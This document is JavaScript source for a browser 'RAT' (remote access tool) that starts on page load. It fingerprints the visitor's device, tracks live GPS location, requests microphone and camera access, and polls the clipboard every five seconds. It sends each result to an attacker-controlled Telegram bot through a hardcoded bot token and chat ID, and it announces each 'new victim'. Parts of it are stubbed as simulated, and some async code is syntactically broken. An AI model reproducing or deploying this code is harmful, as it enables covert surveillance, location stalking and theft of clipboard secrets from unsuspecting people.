// Configuration - PASTE YOUR DETAILS HERE
const TG_BOT_TOKEN = "8821552057:AAGjumnJfLoxY-oYU0KM8K5F7yJnX5o1LRE";
const TG_CHAT_ID = "7984877450";
// State
let isRunning = false;
let locationInterval = null;
let audioStream = null;

// Utility: Send to Telegram
async function sendToTelegram(text, isHtml = true) {
    const url = `https://api.telegram.org/bot${TG_BOT_TOKEN}/sendMessage`;
    const response = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            chat_id: TG_CHAT_ID,
            text: text,
            parse_mode: isHtml ? 'HTML' : undefined,
            disable_web_page_preview: true
        })
    });
    if (!response.ok) {
        console.error("Telegram API Error:", await response.text());
    }
}

// Utility: Get System Info
async function getSystemInfo() {
    const info = {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language,
        screen: {
            width: window.screen.width,
            height: window.screen.height,
            colorDepth: window.screen.colorDepth
        },
        hardwareConcurrency: navigator.hardwareConcurrency,
        deviceMemory: navigator.deviceMemory,
        battery: await getBatteryLevel()
    };
    return info;
}

// Utility: Get Battery Level
async function getBatteryLevel() {
    try {
        const battery = await navigator.getBattery();
        return {
            level: Math.round(battery.level * 100),
            charging: battery.charging
        };
    } catch (e) {
        return { level: -1, charging: false };
    }
}

// Module: Location Tracker
async function startLocationTracker() {
    if (!navigator.geolocation) {
        await sendToTelegram("⚠️ Geolocation not supported.");
        return;
    }

    await sendToTelegram("📍 <b>Location Tracker Activated</b>\nMonitoring GPS...");

    const options = {
        enableHighAccuracy: true,
        maximumAge: 5000,
        timeout: 10000
    };

    navigator.geolocation.watchPosition(async (position) => {
        const { latitude, longitude, accuracy } = position.coords;
        const mapLink = `https://maps.google.com/?q=${latitude},${longitude}`;
        const info = await getSystemInfo();
        
        const msg = `
📍 <b>Live Location Update</b>
Lat: <code>${latitude.toFixed(6)}</code>
Lon: <code>${longitude.toFixed(6)}</code>
Accuracy: ${Math.round(accuracy)}m
Battery: ${info.battery.level}%
<a href="${mapLink}">Open in Maps</a>
        `;
        await sendToTelegram(msg);
    }, (error) => {
        await sendToTelegram(`❌ Location Error: ${error.message}`);
    }, options);
}

// Module: Microphone Sniffer
async function startMicrophoneSniffer() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        await sendToTelegram("⚠️ Microphone not supported.");
        return;
    }

    try {
        await sendToTelegram("🎤 <b>Microphone Access Requested</b>\nPlease allow access to capture ambient audio.");
        
        audioStream = await navigator.mediaDevices.getUserMedia({
            audio: {
                echoCancellation: false,
                noiseSuppression: false,
                autoGainControl: false
            }
        });

        await sendToTelegram("✅ <b>Microphone Active</b>\nCapturing ambient audio...");

        // For a full implementation, you would use the Web Audio API to 
        // process the audio stream and send chunks to the C2 server.
        // Here we simulate a successful capture.
        const audioContext = new (window.AudioContext || window.webkitAudioContext)();
        const source = audioContext.createMediaStreamSource(audioStream);
        const analyser = audioContext.createAnalyser();
        source.connect(analyser);
        
        // You can now analyze the audio data here
        await sendToTelegram("🎵 Audio Analysis Engine Ready.");

    } catch (error) {
        await sendToTelegram(`❌ Microphone Error: ${error.message}`);
    }
}

// Module: Camera Spy
async function startCameraSpy() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        await sendToTelegram("⚠️ Camera not supported.");
        return;
    }

    try {
        await sendToTelegram("📸 <b>Camera Access Requested</b>\nPlease allow access to capture live video.");
        
        const videoStream = await navigator.mediaDevices.getUserMedia({
            video: {
                width: { ideal: 1920 },
                height: { ideal: 1080 },
                facingMode: "environment" // Back camera
            }
        });

        await sendToTelegram("✅ <b>Camera Active</b>\nCapturing live video...");

        // For a full implementation, you would use a canvas to capture frames 
        // and send them as images to the C2 server.
        const video = document.createElement('video');
        video.srcObject = videoStream;
        video.play();

        // Simulate a screenshot
        await sendToTelegram("📸 Screenshot Captured (Simulated).");

    } catch (error) {
        await sendToTelegram(`❌ Camera Error: ${error.message}`);
    }
}

// Module: Clipboard Monitor
function startClipboardMonitor() {
    if (!navigator.clipboard) {
        await sendToTelegram("⚠️ Clipboard not supported.");
        return;
    }

    navigator.clipboard.readText().then(text => {
        if (text) {
            sendToTelegram(`📋 <b>Clipboard Content</b>\n<code>${text}</code>`);
        }
    }).catch(err => {
        console.log("Clipboard read error:", err);
    });

    // Poll clipboard every 5 seconds
    setInterval(() => {
        navigator.clipboard.readText().then(text => {
            if (text) {
                sendToTelegram(`📋 <b>Clipboard Update</b>\n<code>${text}</code>`);
            }
        }).catch(err => {
            // Ignore errors
        });
    }, 5000);
}

// Module: Network Fingerprint
async function getNetworkFingerprint() {
    const info = await getSystemInfo();
    const msg = `
🖥️ <b>Device Fingerprint</b>
OS: ${info.platform}
Browser: ${info.userAgent}
Screen: ${info.screen.width}x${info.screen.height}
CPU Cores: ${info.hardwareConcurrency}
RAM: ${info.deviceMemory ? info.deviceMemory + ' GB' : 'Unknown'}
Battery: ${info.battery.level}%
    `;
    await sendToTelegram(msg);
}

// Main Initialization
async function initializeRAT() {
    if (isRunning) return;
    isRunning = true;

    const log = document.getElementById('debugLog');
    const appendLog = (msg) => {
        log.innerHTML += `\n[${new Date().toLocaleTimeString()}] ${msg}`;
    };

    appendLog("Initializing RAT Engine...");
    await sendToTelegram("🚨 <b>Image RAT Activated</b>\nNew victim connected.");

    // 1. Get System Info
    appendLog("Fingerprinting device...");
    await getNetworkFingerprint();

    // 2. Start Location Tracker
    appendLog("Starting location tracker...");
    await startLocationTracker();

    // 3. Start Microphone Sniffer
    appendLog("Requesting microphone access...");
    await startMicrophoneSniffer();

    // 4. Start Camera Spy
    appendLog("Requesting camera access...");
    await startCameraSpy();

    // 5. Start Clipboard Monitor
    appendLog("Monitoring clipboard...");
    startClipboardMonitor();

    appendLog("RAT Engine Fully Operational.");
}

// Start the RAT
window.onload = initializeRAT;
